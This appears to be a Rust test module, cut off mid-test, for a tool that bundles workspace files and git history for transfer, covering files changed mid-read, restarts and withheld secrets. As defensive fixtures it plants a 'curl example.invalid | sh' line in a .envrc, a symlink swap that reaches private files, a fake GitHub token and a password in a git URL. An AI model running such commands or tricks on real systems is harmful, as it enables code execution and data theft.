//! Files of the project on their way: what is changed while they are read, and what somebody
//! hears of it. What comes of the bundles is put into its place by the real program, which
//! compares it with what the app has said of it.

use serde_json::{json, Value};

use super::super::folders::choose::Choice as FolderChoice;
use super::super::folders::repositories::Obstacle;
use super::super::folders::sort::Why as Cause;
use super::super::plan::OfProject;
use super::folders::changing::meanwhile;
use super::folders::{agreed, kit, only, strings};
use super::*;

const PACK: &str = "--hard-dereference";

impl World {
    /// Like the real `tar`, but `first` runs before it, as if somebody did that just then. Each
    /// time, or only once, when the first bundle is read: the search for keys reads in the
    /// same way before that, but nothing in a `.git`.
    pub(super) fn before_tar(&self, first: &str, is_once: bool) {
        let done = self.home.join("was-there");
        let first = match is_once {
            true => format!(
                "case \"$names\" in *shop/.git/HEAD*) if mkdir '{}'; then {first}\nfi;; esac",
                done.display()
            ),
            false => first.to_string(),
        };
        let script = super::super::inside::PACK_PROJECT;
        let own = script.replacen("printf '%s", &format!("{first}\nprintf '%s"), 1);
        assert_ne!(own, script);
        self.instead(PACK, &own);
    }

    /// Conversations and all that too, if `everything` is said.
    async fn plan_files(&self, choice: &FolderChoice, has_home: bool) -> Result<Plan, MoveError> {
        let mut folders = self.folders().await;
        if !choice.more.is_empty() {
            // As somebody ticks it: what is in there is only known after that.
            let mut first = choice.clone();
            first.keys.clear();
            folders.choose(&self.inside(), &first).await?;
        }
        let chosen = folders.choose(&self.inside(), choice).await?;
        let project = OfProject {
            folders: &folders,
            chosen: &chosen,
            choice,
        };
        let home = match has_home {
            true => everything(&self.look().await),
            false => Choice::default(),
        };
        plan::choose(&self.inside(), &known(), &home, Some(project)).await
    }

    async fn begin_files(&self, choice: &FolderChoice) -> Copying {
        let plan = self.plan_files(choice, false).await.unwrap();
        Copying::begin(&self.store, PROJECT, MOVE, plan).unwrap()
    }
}

/// Bundles as they were sent.
#[derive(Default)]
pub(super) struct Sent(pub Vec<Vec<u8>>);

impl Sent {
    async fn next(&mut self, world: &World, copying: &mut Copying) -> bool {
        let number = self.0.len() as u32 + 1;
        let next = copying.bundle(&world.inside(), number).await.unwrap();
        let Some(bundle) = next else { return false };
        let data = whole(copying, &bundle).await;
        assert!(data.len() as u64 <= copying.plan().announced().of_project.unwrap().largest);
        copying.has_arrived(number).unwrap();
        self.0.push(data);
        true
    }

    async fn rest(&mut self, world: &World, copying: &mut Copying) {
        while self.next(world, copying).await {
            assert!(self.0.len() < 40, "it never comes to an end");
        }
    }

    /// The paths of the files in one of them, below `/workspace`.
    fn files(&self, number: usize) -> Vec<String> {
        let files = unpacked(&self.0[number - 1], number as u32);
        let paths = files.iter().map(|file| file.path.as_str());
        let mut paths: Vec<String> = paths
            .map(|path| path.replacen("workspace/", "", 1))
            .collect();
        paths.sort();
        paths
    }

    /// What the program in the system says of each folder and loose file, and where it is.
    fn arrive(&self, plan: &Value) -> Option<(tempfile::TempDir, Vec<Value>)> {
        let root = tempfile::tempdir().unwrap();
        let there = root.path().join("there");
        std::fs::create_dir(&there).unwrap();
        let bundles = self.0.iter().enumerate();
        let bundles: Vec<PathBuf> = bundles
            .map(|(at, data)| put(root.path(), &format!("sent/{at}"), data))
            .collect();
        let said = kit(
            &["bundles", there.to_str().unwrap()],
            &json!({"bundles": bundles, "plan": plan}),
        )?;
        let items = said["items"].as_array().unwrap();
        let of_project = |item: &&Value| item["kind"] == "folder" || item["kind"] == "file";
        Some((root, items.iter().filter(of_project).cloned().collect()))
    }

    /// All is in its place, and git finds there what it has found here.
    pub(super) fn arrives_well(&self, plan: &Value) -> Option<tempfile::TempDir> {
        let (root, items) = self.arrive(plan)?;
        for item in &items {
            let odd = ["differs", "differs_more", "history", "to", "why"];
            let is_good =
                item["status"] == "placed" && odd.iter().all(|key| item.get(key).is_none());
            assert!(is_good, "{item}");
        }
        Some(root)
    }
}

pub(super) fn there(root: &tempfile::TempDir, path: &str) -> String {
    let path = root.path().join("there/workspace").join(path);
    std::fs::read_to_string(&path).unwrap_or_else(|error| panic!("{}: {error}", path.display()))
}

pub(super) fn is_there(root: &tempfile::TempDir, path: &str) -> bool {
    let path = root.path().join("there/workspace").join(path);
    path.symlink_metadata().is_ok()
}

pub(super) fn project() -> World {
    let world = World::new();
    world.repository("shop");
    world.work("shed/a.txt", "a\n");
    world.work("shed/b/c.txt", "c\n");
    world.work("list.txt", "beans\n");
    world
}

pub(super) fn choice() -> FolderChoice {
    FolderChoice {
        loose: strings(&["list.txt"]),
        ..agreed(&["shop", "shed"], &["shop"])
    }
}

/// What the service is told of it.
fn told(copying: &Copying) -> Value {
    let size = copying.plan().announced();
    let more = size.of_project.unwrap();
    json!({
        "files": size.files, "bytes": size.bytes, "workspace_files": more.files,
        "workspace_bytes": more.bytes, "largest": more.largest,
    })
}

fn why_of(copying: &Copying, path: &str) -> Option<StayedWhy> {
    let mut all = copying.stayed();
    all.find(|one| one.path == format!("workspace/{path}"))
        .map(|one| one.why)
}

/// A token that is none: in this file it is in two parts.
pub(super) fn a_key() -> String {
    format!("ghp{}16C7e42F292c6912E7710c838347Ae178B4a", '_')
}

// ── when nothing changes ─────────────────────────────────────────────────────

#[tokio::test]
async fn a_project_goes_in_one_bundle_and_is_looked_at_once_more() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    // Nothing had changed, so nothing is said twice.
    assert_eq!(sent.0.len(), 1);
    assert_eq!(copying.missing().files, 0);
    let seen = copying.plan().project.as_ref().unwrap().seen_files;
    assert_eq!(sent.files(1).len() as u64, seen);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "list.txt"), "beans\n");
        assert_eq!(there(&root, "shop/a.txt"), "changed\n");
        assert!(!is_there(&root, "shop/ignored"));
        let at = root.path().join("there/workspace/shop");
        let status = super::folders::git(&at, &["status", "--porcelain"]);
        assert_eq!(status, world.git("shop", &["status", "--porcelain"]));
    }
}

#[tokio::test]
async fn conversations_go_first_and_never_twice() {
    let world = World::filled();
    for (path, data) in [("shed/a.txt", "a\n"), ("shed/b.txt", "b\n")] {
        world.work(path, data);
    }
    let plan = world.plan_files(&only(&["shed"]), true).await.unwrap();
    let without = world
        .choose(&everything(&world.look().await))
        .await
        .unwrap();
    assert_eq!(plan.seen_files(), without.files + 2);
    let mut copying = Copying::begin(&world.store, PROJECT, MOVE, plan).unwrap();
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/a.txt", "another a\n");
    sent.rest(&world, &mut copying).await;
    assert_eq!(sent.files(1).len() as u64, without.files);
    assert!(!sent.files(1).iter().any(|path| path.starts_with("shed")));
    assert_eq!(sent.files(2), ["shed/a.txt", "shed/b.txt"]);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shed/a.txt"), "another a\n");
    }
    // An older app would take it for one of its own, and end in the middle.
    let saved = std::fs::read_to_string(world.store.join(PROJECT).join("plan.json")).unwrap();
    assert!(saved.starts_with("{\"version\":2,"));
}

#[tokio::test]
async fn a_copy_without_files_is_what_it_was() {
    let world = World::filled();
    let copying = world.begin().await;
    let saved = std::fs::read_to_string(world.store.join(PROJECT).join("plan.json")).unwrap();
    assert!(saved.starts_with("{\"version\":1,") && !saved.contains("project\":{"));
    assert_eq!(copying.plan().announced().of_project, None);
}

// ── what is changed meanwhile ────────────────────────────────────────────────

#[tokio::test]
async fn what_was_changed_is_sent_once_more_at_the_end() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/a.txt", "written meanwhile\n");
    world.work("shed/new.txt", "new\n");
    std::fs::remove_file(world.workspace.join("shed/b/c.txt")).unwrap();
    world.commit("shop", "third");
    sent.rest(&world, &mut copying).await;
    assert_eq!(sent.0.len(), 2);
    assert!(sent.files(2).contains(&"shed/a.txt".to_string()));
    assert!(!sent.files(2).contains(&"shop/dir/run.sh".to_string()));
    assert_eq!(copying.missing().files, 0);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shed/a.txt"), "written meanwhile\n");
        assert_eq!(there(&root, "shed/new.txt"), "new\n");
        assert!(!is_there(&root, "shed/b/c.txt"));
    }
}

#[tokio::test]
async fn whoever_works_on_and_on_does_not_keep_the_copy_from_its_end() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    let mut number = 0;
    while sent.next(&world, &mut copying).await {
        number += 1;
        assert!(number < 5, "it never comes to an end");
        world.work("shed/a.txt", format!("version {number}\n"));
    }
    assert_eq!(number, 2);
    sent.arrives_well(&told(&copying));
}

#[tokio::test]
async fn a_file_that_grows_while_it_is_read_comes_as_it_is_at_the_end() {
    let world = project();
    let a = world.workspace.join("shed/a.txt");
    world.before_tar(&format!("sleep 0.2; echo more >> '{}'", a.display()), true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert_eq!(sent.0.len(), 2);
    assert_eq!(sent.files(2), ["shed/a.txt"]);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shed/a.txt"), "a\nmore\n");
    }
}

#[tokio::test]
async fn a_file_that_never_rests_comes_all_the_same() {
    let world = project();
    let a = world.workspace.join("shed/a.txt");
    world.before_tar(&format!("sleep 0.2; echo more >> '{}'", a.display()), false);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.0.len() <= 6, "{}", sent.0.len());
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(there(&root, "shed/a.txt").starts_with("a\nmore\n"));
    }
}

#[tokio::test]
async fn a_file_that_vanishes_while_it_is_read_is_no_error() {
    let world = project();
    let c = world.workspace.join("shed/b/c.txt");
    world.before_tar(&format!("rm '{}'", c.display()), true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    // Nobody misses one file of a folder: it was removed.
    assert_eq!(copying.missing().files, 0);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/b/c.txt"));
    }
}

/// `tar` follows a folder that has become a link. Whoever makes one could have it read
/// anything in the container.
#[tokio::test]
async fn what_lies_behind_a_link_in_the_place_of_a_folder_does_not_come() {
    let world = project();
    let mark = "not for anybody";
    let secret = put(&world.home, "private/c.txt", mark);
    let old = std::fs::File::options().write(true).open(&secret).unwrap();
    let time = std::time::SystemTime::now() - std::time::Duration::from_secs(9000);
    old.set_modified(time).unwrap();
    let b = world.workspace.join("shed/b");
    let from = secret.parent().unwrap();
    world.before_tar(
        &format!(
            "rm -r '{0}'; ln -s '{1}' '{0}'",
            b.display(),
            from.display()
        ),
        true,
    );
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    for (at, data) in sent.0.iter().enumerate() {
        let files = unpacked(data, at as u32 + 1);
        let has_mark = |file: &Packed| String::from_utf8_lossy(&file.data).contains(mark);
        assert!(!files.iter().any(has_mark), "in bundle {}", at + 1);
    }
    // Now it is a link that leads out, and those stay.
    let why = Some(StayedWhy::CannotCome(Cause::Link));
    assert_eq!(why_of(&copying, "shed/b"), why);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/b"));
    }
}

/// Each look finds it, and each time it is away when it is read.
#[tokio::test]
async fn a_file_that_can_never_be_read_is_named_and_no_old_one_stays_there() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    let (a, away) = (world.workspace.join("shed/a.txt"), world.home.join("away"));
    world.work("shed/a.txt", "another one\n");
    let hide = format!(
        "if mv '{0}' '{1}'; then trap \"mv '{1}' '{0}'\" EXIT; fi 2>/dev/null",
        a.display(),
        away.display()
    );
    world.before_tar(&hide, false);
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "shed/a.txt"), Some(StayedWhy::Gone));
    assert_eq!(copying.missing().files, 1);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/a.txt"));
    }
}

#[tokio::test]
async fn a_file_that_grows_too_large_while_it_is_read_does_not_come() {
    let world = project();
    let a = world.workspace.join("shed/a.txt");
    world.before_tar(
        &format!("sleep 1.1; truncate -s 300M '{}'", a.display()),
        true,
    );
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    for number in 1..=sent.0.len() {
        let files = sent.files(number);
        assert!(!files.contains(&"shed/a.txt".to_string()), "{number}");
    }
    assert_eq!(why_of(&copying, "shed/a.txt"), Some(StayedWhy::Grown));
}

/// `tar` fills up a file that becomes shorter while it reads it, and says so.
#[tokio::test]
async fn a_file_that_was_filled_up_with_zeros_is_read_again() {
    let world = project();
    let (a, old) = (world.workspace.join("shed/a.txt"), world.home.join("old"));
    let shrinks = format!(
        "mv '{0}' '{1}'; printf '\\0\\0' >'{0}'; touch -r '{1}' '{0}'; \
         trap \"mv '{1}' '{0}'; echo 'tar: ./shed/a.txt: File shrank by 2 bytes; padding with zeros' >&2\" EXIT",
        a.display(),
        old.display()
    );
    world.before_tar(&shrinks, true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    assert!(world.home.join("was-there").exists() && !old.exists());
    let files = unpacked(&sent.0[0], 1);
    let a = files
        .iter()
        .find(|file| file.path == "workspace/shed/a.txt");
    assert_eq!(a.unwrap().data, b"a\n");
}

// ── what must not come without a yes ─────────────────────────────────────────

#[tokio::test]
async fn a_key_that_is_new_does_not_come_and_is_named() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/notes.txt", format!("token: {}\n", a_key()));
    world.work("shed/a.txt", format!("{}\n", a_key()));
    sent.rest(&world, &mut copying).await;
    for path in ["shed/notes.txt", "shed/a.txt"] {
        assert_eq!(why_of(&copying, path), Some(StayedWhy::HasKey), "{path}");
    }
    assert_eq!(copying.missing().files, 2);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/notes.txt"));
        // What was there of it before had no key, but is not the file any more.
        assert!(!is_there(&root, "shed/a.txt"));
    }
}

#[tokio::test]
async fn a_key_that_is_written_between_the_look_and_the_reading_does_not_come() {
    let world = project();
    let a = world.workspace.join("shed/a.txt");
    let write = format!("sleep 1.1; echo 'token: {}' > '{}'", a_key(), a.display());
    world.before_tar(&write, true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    for (at, data) in sent.0.iter().enumerate() {
        let files = unpacked(data, at as u32 + 1);
        let has_key = |file: &Packed| String::from_utf8_lossy(&file.data).contains(&a_key());
        assert!(!files.iter().any(has_key), "in bundle {}", at + 1);
    }
    assert_eq!(why_of(&copying, "shed/a.txt"), Some(StayedWhy::HasKey));
    sent.arrives_well(&told(&copying));
}

/// The yes was to a file with an odd name, in which nothing was found.
#[tokio::test]
async fn a_yes_to_a_name_is_none_to_a_key_that_is_written_into_it() {
    let world = project();
    let path = "shop/src/secrets.rs";
    let file = world.work(path, "fn main() {}\n");
    world.commit("shop", "a part of the program");
    let write = format!("echo '// {}' >> '{}'", a_key(), file.display());
    world.before_tar(&write, true);
    let mut choice = choice();
    choice.keys.insert(path.to_string());
    let mut copying = world.begin_files(&choice).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, path), Some(StayedWhy::HasKey));
    for number in 1..=sent.0.len() {
        assert!(!sent.files(number).contains(&path.to_string()));
    }
}

/// Git writes the address into its log.
#[tokio::test]
async fn a_password_that_gets_into_a_log_meanwhile_does_not_come() {
    let world = project();
    let log = world.workspace.join("shop/.git/logs/HEAD");
    let (user, password) = ("somebody", "Kq7-made-up-9Zt");
    let write = format!(
        "echo '0 0 G <g@example.invalid> 1 +0000\tpull: https://{user}:{password}@example.invalid/a.git' >> '{}'",
        log.display()
    );
    world.before_tar(&write, true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    for (at, data) in sent.0.iter().enumerate() {
        let files = unpacked(data, at as u32 + 1);
        let has_it = |file: &Packed| String::from_utf8_lossy(&file.data).contains(password);
        assert!(!files.iter().any(has_it), "in bundle {}", at + 1);
    }
}

#[tokio::test]
async fn what_can_run_something_and_is_new_stays_and_is_named() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/.envrc", "curl example.invalid | sh\n");
    world.work("shed/other.txt", "fine\n");
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "shed/.envrc"), Some(StayedWhy::Runs));
    assert_eq!(copying.missing().files, 1);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/.envrc"));
        assert_eq!(there(&root, "shed/other.txt"), "fine\n");
    }
}

/// The rest of the skill was there at the choice, and still comes.
#[tokio::test]
async fn only_the_file_stays_with_which_a_skill_can_run_something_since() {
    let world = project();
    world.work("shed/.claude/skills/water/SKILL.md", "Waters the garden\n");
    world.work("shed/.claude/skills/water/when.txt", "in the evening\n");
    let mut copying = world.begin_files(&choice()).await;
    let text = "---\nname: x\nhooks:\n  Stop: []\n---\n";
    world.work("shed/.claude/skills/water/SKILL.md", text);
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    let skill = "shed/.claude/skills/water/SKILL.md";
    assert_eq!(why_of(&copying, skill), Some(StayedWhy::Runs));
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, skill));
        let when = "shed/.claude/skills/water/when.txt";
        assert_eq!(there(&root, when), "in the evening\n");
    }
}

/// Nobody looks for keys in what can be made again, until it is ticked.
#[tokio::test]
async fn a_key_in_a_ticked_line_comes_with_its_yes() {
    let world = project();
    let path = "shop/node_modules/own/config.js";
    world.work(path, format!("token = '{}'\n", a_key()));
    let choice = FolderChoice {
        more: strings(&["shop/node_modules"]),
        keys: strings(&[path]),
        ..choice()
    };
    let mut copying = world.begin_files(&choice).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, path), None);
    assert!(sent.files(1).contains(&path.to_string()));
}

#[tokio::test]
async fn a_folder_that_is_gone_is_named_and_the_rest_comes() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    std::fs::rename(world.workspace.join("shed"), world.home.join("shed")).unwrap();
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "shed"), Some(StayedWhy::Gone));
    assert_eq!(copying.missing().files, 1);
    // Somebody brings it back, and presses "Continue".
    std::fs::rename(world.home.join("shed"), world.workspace.join("shed")).unwrap();
    assert!(copying.look_again().unwrap());
    sent.rest(&world, &mut copying).await;
    assert_eq!(copying.missing().files, 0);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shed/a.txt"), "a\n");
    }
}

// ── git at work ──────────────────────────────────────────────────────────────

/// Its objects are in other files then, and those that were asked for are gone.
#[tokio::test]
async fn a_repository_that_is_packed_while_it_is_read_comes_whole() {
    let world = project();
    let shop = world.workspace.join("shop");
    let pack = format!("git -C '{}' gc -q --prune=now 2>/dev/null", shop.display());
    world.before_tar(&pack, true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.0.len() > 1);
    assert_eq!(copying.missing().files, 0);
    sent.arrives_well(&told(&copying));
}

/// With one of these the system would let the whole history go.
#[tokio::test]
async fn packed_refs_come_without_those_that_have_no_place() {
    let world = project();
    let head = world.git("shop", &["rev-parse", "HEAD"]);
    let replaces = format!("refs/replace/{}", head.trim());
    world.git("shop", &["update-ref", &replaces, "HEAD~1"]);
    world.git("shop", &["pack-refs", "--all"]);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    let files = unpacked(&sent.0[0], 1);
    let refs = files
        .iter()
        .find(|file| file.path == "workspace/shop/.git/packed-refs");
    let refs = String::from_utf8(refs.unwrap().data.clone()).unwrap();
    assert!(
        refs.contains("refs/heads/side") && !refs.contains("refs/replace"),
        "{refs}"
    );
}

#[tokio::test]
async fn a_repository_that_is_packed_meanwhile_comes_whole() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.git("shop", &["gc", "-q", "--prune=now"]);
    sent.rest(&world, &mut copying).await;
    assert_eq!(copying.missing().files, 0);
    sent.arrives_well(&told(&copying));
}

#[tokio::test]
async fn a_repository_in_which_somebody_never_rests_comes_without_its_history() {
    let world = project();
    let shop = world.workspace.join("shop");
    let commit = format!(
        "sleep 0.2; (cd '{}' && export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 && \
         git -c user.name=G -c user.email=g@example.invalid commit -q --allow-empty -m more) >/dev/null 2>&1",
        shop.display()
    );
    world.before_tar(&commit, false);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    let why = Some(StayedWhy::History(Obstacle::Busy));
    assert_eq!(why_of(&copying, "shop"), why);
    assert_eq!(copying.missing().files, 1);
    if let Some((root, items)) = sent.arrive(&told(&copying)) {
        assert!(
            items.iter().all(|item| item["status"] == "placed"),
            "{items:?}"
        );
        assert_eq!(there(&root, "shop/a.txt"), "changed\n");
        assert!(!is_there(&root, "shop/.git"));
    }
}

/// Three times it changes while git is asked: one look gives up then, and another one follows.
#[tokio::test]
async fn somebody_who_is_soon_done_in_a_repository_is_waited_for() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let times = world.home.join("times");
    meanwhile(
        &world,
        &format!(
            "echo >>'{0}'; [ $(wc -l <'{0}') -gt 3 ] || touch .git/HEAD",
            times.display()
        ),
    );
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    assert!(sent.files(1).contains(&"shop/.git/HEAD".to_string()));
}

#[tokio::test]
async fn a_new_key_in_a_history_that_has_a_yes_needs_another() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shop/id_ed25519", "x\n");
    world.commit("shop", "a key");
    sent.rest(&world, &mut copying).await;
    // It is new, but nobody can say that it was not among the objects that were sent.
    assert_eq!(why_of(&copying, "shop"), Some(StayedWhy::HistoryKeySent));
    if let Some((root, _)) = sent.arrive(&told(&copying)) {
        assert!(!is_there(&root, "shop/.git") && !is_there(&root, "shop/id_ed25519"));
    }
}

/// The yes was to what was shown, and what is not known now was known then. To delete a file is
/// work as usual, and all that was in it when somebody chose had been looked at.
#[tokio::test]
async fn a_history_goes_on_as_long_as_nothing_new_is_held_against_it() {
    for (what, comes) in [("deleted", true), ("too large", false)] {
        let world = project();
        world.init("yard");
        world.work("yard/a", "a\n");
        world.work("yard/b", "b\n");
        world.commit("yard", "one");
        let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
        let mut sent = Sent::default();
        assert!(sent.next(&world, &mut copying).await);
        if comes {
            std::fs::remove_file(world.workspace.join("yard/b")).unwrap();
        } else {
            world.work("yard/long", "a line\n".repeat(2_500_000));
        }
        world.commit("yard", "two");
        world.work("yard/a", "changed\n");
        // Once more, but not committed.
        if comes {
            world.git("yard", &["checkout", "-q", "HEAD~1", "--", "b"]);
            std::fs::remove_file(world.workspace.join("yard/b")).unwrap();
        }
        sent.rest(&world, &mut copying).await;
        let why = (!comes).then_some(StayedWhy::HistoryUnsure);
        assert_eq!(why_of(&copying, "yard"), why, "{what}");
        if let Some((root, _)) = sent.arrive(&told(&copying)) {
            assert_eq!(is_there(&root, "yard/.git"), comes, "{what}");
            assert_eq!(there(&root, "yard/a"), "changed\n");
        }
    }
}

/// Somebody saw that only the files come. That stays so, also if nothing would be asked now.
#[tokio::test]
async fn a_history_without_a_yes_does_not_come_later_by_itself() {
    let world = project();
    let choice = only(&["shop", "shed"]);
    let mut copying = world.begin_files(&choice).await;
    world.git("shop", &["checkout", "-q", "HEAD", "--", "gone.txt"]);
    let clean = world.folders().await;
    assert!(clean.against.iter().all(|one| one.is_clean()));
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    // It was said before, so nobody has to hear it again.
    assert_eq!(why_of(&copying, "shop"), None);
    if let Some((root, _)) = sent.arrive(&told(&copying)) {
        assert!(is_there(&root, "shop/gone.txt") && !is_there(&root, "shop/.git"));
    }
}

// ── a break ──────────────────────────────────────────────────────────────────

/// Then nobody knows what is in the system.
#[tokio::test]
async fn without_the_list_of_what_was_sent_nothing_goes_on() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    drop(copying);
    let list = world.store.join(PROJECT).join("files-1.json");
    std::fs::rename(list, world.home.join("list")).unwrap();
    let mut copying = Copying::open(&world.store, PROJECT).unwrap().unwrap();
    let next = copying.bundle(&world.inside(), 2).await;
    assert!(matches!(next, Err(MoveError::WrongBundle)), "{next:?}");
}

/// The app is closed after each bundle, and once more while it makes one.
#[tokio::test]
async fn after_a_restart_it_goes_on_with_what_is_not_there_yet() {
    let world = project();
    // Two files that do not fit into one bundle: sparse, so nobody has to write them.
    for name in ["one", "two"] {
        let file = std::fs::File::create(world.work(&format!("shed/{name}.bin"), "")).unwrap();
        file.set_len(130 << 20).unwrap();
    }
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    let mut is_first = true;
    loop {
        let number = sent.0.len() as u32 + 1;
        if is_first {
            let inside = world.inside();
            let making = copying.bundle(&inside, number);
            let _ = tokio::time::timeout(std::time::Duration::from_millis(300), making).await;
            is_first = false;
        }
        drop(copying);
        copying = Copying::open(&world.store, PROJECT).unwrap().unwrap();
        if !sent.next(&world, &mut copying).await {
            break;
        }
        world.work("shed/a.txt", format!("after bundle {number}\n"));
    }
    assert!(sent.0.len() >= 3, "{}", sent.0.len());
    let large = (1..=sent.0.len()).flat_map(|number| sent.files(number));
    let large: Vec<String> = large.filter(|path| path.ends_with(".bin")).collect();
    assert_eq!(large.len(), 2, "sent again: {large:?}");
    sent.arrives_well(&told(&copying));
}

#[tokio::test]
async fn a_bundle_that_was_lost_here_is_made_again() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let first = copying.bundle(&world.inside(), 1).await.unwrap().unwrap();
    copying.has_arrived(1).unwrap();
    world.work("shed/a.txt", "since\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert_eq!(sent.files(1).len() as u64, first.files);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shed/a.txt"), "since\n");
    }
}

#[tokio::test]
async fn more_than_was_announced_is_never_sent() {
    let world = project();
    let mut plan = world.plan_files(&choice(), false).await.unwrap();
    let project = plan.project.as_mut().unwrap();
    project.bytes = project.seen_bytes + 10;
    let mut copying = Copying::begin(&world.store, PROJECT, MOVE, plan).unwrap();
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/new.txt", "much more than ten bytes\n");
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("shed/new.txt"));
    assert_eq!(why_of(&copying, "shed/new.txt"), Some(StayedWhy::NoRoom));
    assert_eq!(copying.missing().files, 1);
    sent.arrives_well(&told(&copying));
}

#[tokio::test]
async fn more_files_than_were_announced_are_never_sent() {
    let world = project();
    let mut plan = world.plan_files(&choice(), false).await.unwrap();
    let project = plan.project.as_mut().unwrap();
    project.files = project.seen_files + 20;
    let mut copying = Copying::begin(&world.store, PROJECT, MOVE, plan).unwrap();
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    for number in 0..30 {
        world.work(&format!("shed/new{number}.txt"), "n\n");
    }
    let error = copying.bundle(&world.inside(), 2).await.unwrap_err();
    assert_eq!(error, MoveError::Outgrown);
}

/// A database, or the image of a disk. Sparse, so nobody has to write it.
fn large(world: &World, path: &str, megabytes: u64) {
    let file = std::fs::File::options()
        .write(true)
        .create(true)
        .truncate(false)
        .open(world.workspace.join(path))
        .unwrap();
    file.set_len(megabytes << 20).unwrap();
}

fn touch(world: &World, path: &str) {
    use std::os::unix::fs::FileExt;
    let file = std::fs::File::options()
        .write(true)
        .open(world.workspace.join(path))
        .unwrap();
    file.write_at(b"1", 5).unwrap();
}

#[tokio::test]
async fn a_large_file_that_was_changed_is_sent_once_more() {
    let world = project();
    large(&world, "shed/big.img", 300);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    touch(&world, "shed/big.img");
    sent.rest(&world, &mut copying).await;
    assert_eq!(copying.missing().files, 0);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        let there = root.path().join("there/workspace/shed/big.img");
        assert_eq!(std::fs::read(there).unwrap()[5], b'1');
    }
}

#[tokio::test]
async fn a_large_file_without_room_is_left_out_and_the_rest_goes_on() {
    let world = project();
    large(&world, "shed/big.img", 300);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    for _ in 0..4 {
        // It is changed after each bundle, and there is room for one more time only.
        if !sent.next(&world, &mut copying).await {
            break;
        }
        touch(&world, "shed/big.img");
        world.work("shed/a.txt", format!("after {}\n", sent.0.len()));
    }
